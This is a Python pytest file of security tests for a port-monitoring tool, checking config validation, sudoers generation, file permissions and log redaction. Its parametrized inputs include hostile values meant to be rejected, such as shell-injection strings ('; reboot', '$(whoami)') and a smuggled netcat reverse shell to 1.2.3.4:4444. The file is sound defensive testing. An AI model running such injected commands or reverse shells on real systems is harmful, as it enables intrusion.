"""Security-focused tests: injection, permissions, sudoers generation, least privilege."""

from __future__ import annotations

import asyncio
import os
from dataclasses import replace
from pathlib import Path

import pytest

from portlistener.config import ConfigError, load_config
from portlistener.logging_config import RedactingFilter
from portlistener.recovery import RecoveryEngine, validate_recovery_command
from scripts.generate_sudoers import escape_sudoers_arg
from scripts.generate_sudoers import generate as generate_sudoers
from tests.conftest import base_config_dict, write_yaml


@pytest.mark.parametrize(
    "malicious",
    [
        "127.0.0.1; reboot",
        "127.0.0.1 $(whoami)",
        "127.0.0.1\nreboot",
        "127.0.0.1 && id",
        "127.0.0.1|nc -e /bin/sh 1.2.3.4 4444",
        "http://evil.com/",
    ],
)
def test_malicious_host_rejected(tmp_path: Path, malicious: str) -> None:
    data = base_config_dict()
    data["targets"][0]["host"] = malicious
    with pytest.raises(ConfigError):
        load_config(write_yaml(tmp_path / "evil.yaml", data), env={}, check_permissions=False)


def test_control_chars_in_target_name_rejected(tmp_path: Path) -> None:
    data = base_config_dict()
    data["targets"][0]["name"] = "VPN\nINFO: forged log line"
    with pytest.raises(ConfigError, match="control characters"):
        load_config(write_yaml(tmp_path / "evil.yaml", data), env={}, check_permissions=False)


def test_shell_metacharacters_in_recovery_command_rejected(tmp_path: Path) -> None:
    for argv in [
        ["/usr/bin/systemctl", "restart", "nginx; reboot"],
        ["/usr/bin/systemctl", "restart", "$(id)"],
        ["/usr/bin/systemctl", "restart", "nginx && id"],
        ["/bin/sh", "-c", "reboot"],
    ]:
        data = base_config_dict()
        data["targets"][0]["recovery"] = {"strategy": "command", "command": argv}
        with pytest.raises(ConfigError):
            load_config(write_yaml(tmp_path / "evil.yaml", data), env={}, check_permissions=False)


def test_yaml_alias_bomb_rejected(tmp_path: Path) -> None:
    # SafeLoader enforces alias limits; nested aliases must not crash or hang.
    data = base_config_dict()
    data["notes"] = "a: &a [x, x, x, x, x]\nb: &b [*a, *a, *a, *a, *a]"
    path = write_yaml(tmp_path / "bomb.yaml", data)
    cfg = load_config(path, env={}, check_permissions=False)
    assert cfg.monitoring.interval == 1
    raw_bomb = tmp_path / "raw_bomb.yaml"
    raw_bomb.write_text(
        "a: &a [x, x, x]\nb: &b [*a, *a, *a]\nc: &c [*b, *b, *b]\n", encoding="utf-8"
    )
    with pytest.raises(ConfigError):
        load_config(raw_bomb, env={}, check_permissions=False)


def test_recovery_engine_revalidates_command_at_execution(tmp_path: Path) -> None:
    cfg = load_config(write_yaml(tmp_path / "c.yaml", base_config_dict()), env={}, check_permissions=False)
    target = cfg.targets[0]
    target = replace(
        target,
        recovery=replace(target.recovery, strategy="command", command=("/bin/sh", "-c", "id")),
    )
    from portlistener.state import StateRegistry

    engine = RecoveryEngine(cfg, executor=object())  # type: ignore[arg-type]
    result = asyncio.run(engine.recover(target, StateRegistry(cfg).states[target.name]))
    assert result.success is False
    assert "not allowlisted" in result.reason


@pytest.mark.skipif(os.name != "posix", reason="POSIX file permissions")
def test_config_permissions_enforced(tmp_path: Path) -> None:
    path = write_yaml(tmp_path / "c.yaml", base_config_dict())
    os.chmod(path, 0o666)
    with pytest.raises(ConfigError, match="writable"):
        load_config(path, env={}, check_permissions=True)
    os.chmod(path, 0o640)
    cfg = load_config(path, env={}, check_permissions=True)
    assert cfg.targets[0].name == "Local TCP"


def test_sudoers_generator_no_wildcards_and_proper_escaping(tmp_path: Path) -> None:
    data = base_config_dict()
    data["targets"][0]["recovery"] = {"strategy": "systemd", "service": "nginx"}
    path = write_yaml(tmp_path / "c.yaml", data)
    content = generate_sudoers(path)
    assert "ALL=(root) NOPASSWD:" in content
    assert "/usr/bin/systemctl restart nginx.service" in content
    assert "/usr/bin/systemctl is-active nginx.service" in content
    assert "PL_REBOOT" not in content
    assert "*" not in content.split("\n")[-3]  # no command wildcards
    assert escape_sudoers_arg("/usr/bin/systemctl restart a,b") == "/usr/bin/systemctl\\ restart\\ a\\,b"


def test_sudoers_generator_includes_reboot_only_when_enabled(tmp_path: Path) -> None:
    data = base_config_dict()
    data["recovery"]["reboot"] = {"enabled": True}
    content = generate_sudoers(write_yaml(tmp_path / "c.yaml", data))
    assert "Cmnd_Alias PL_REBOOT = /usr/bin/systemctl reboot" in content


def test_redacting_filter_handles_multiple_secrets() -> None:
    import logging

    record = logging.LogRecord("t", logging.INFO, "f", 1, "key=%s %s", ("super-secret", "ok"), None)
    RedactingFilter(("super-secret",)).filter(record)
    assert "super-secret" not in record.getMessage()
    assert "***REDACTED***" in record.getMessage()


def test_bot_token_pattern_redacted() -> None:
    import logging

    token = "987654321:ABCDEFGHIJKLMNOPQRSTUVWXYZ123456789"
    record = logging.LogRecord("t", logging.INFO, "f", 1, f"url https://api.telegram.org/bot{token}/sendMessage", (), None)
    RedactingFilter().filter(record)
    assert token not in record.getMessage()
    assert "bot***:***" in record.getMessage()


def test_recovery_command_validation_direct() -> None:
    with pytest.raises(ValueError):
        validate_recovery_command(("/usr/bin/systemctl", "restart nginx; reboot"), ("/usr/bin/systemctl",))
    assert validate_recovery_command(
        ("/usr/bin/systemctl", "restart", "nginx.service"), ("/usr/bin/systemctl",)
    ) == ("/usr/bin/systemctl", "restart", "nginx.service")
